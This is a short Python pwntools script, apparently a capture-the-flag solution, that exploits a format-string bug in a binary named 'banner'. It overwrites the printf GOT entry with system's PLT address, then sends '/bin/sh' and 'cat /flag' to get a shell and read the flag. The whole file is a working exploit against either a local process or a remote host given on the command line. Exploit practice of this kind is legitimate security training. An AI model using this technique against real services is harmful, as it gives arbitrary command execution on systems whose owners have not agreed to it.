#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./banner')

PRINTF_GOT = 0x404010
SYSTEM_PLT = 0x401040
OFFSET = 38

p.recvuntil('横幅标题：'.encode())
p.sendline(fmtstr_payload(OFFSET, {PRINTF_GOT: SYSTEM_PLT}))

# 署名处的 printf 已经变成 system
p.recvuntil('署名：'.encode())
p.sendline(b'/bin/sh')
sleep(0.3)
p.sendline(b'cat /flag')

print(p.recvall(timeout=3).decode(errors='replace'), end='')
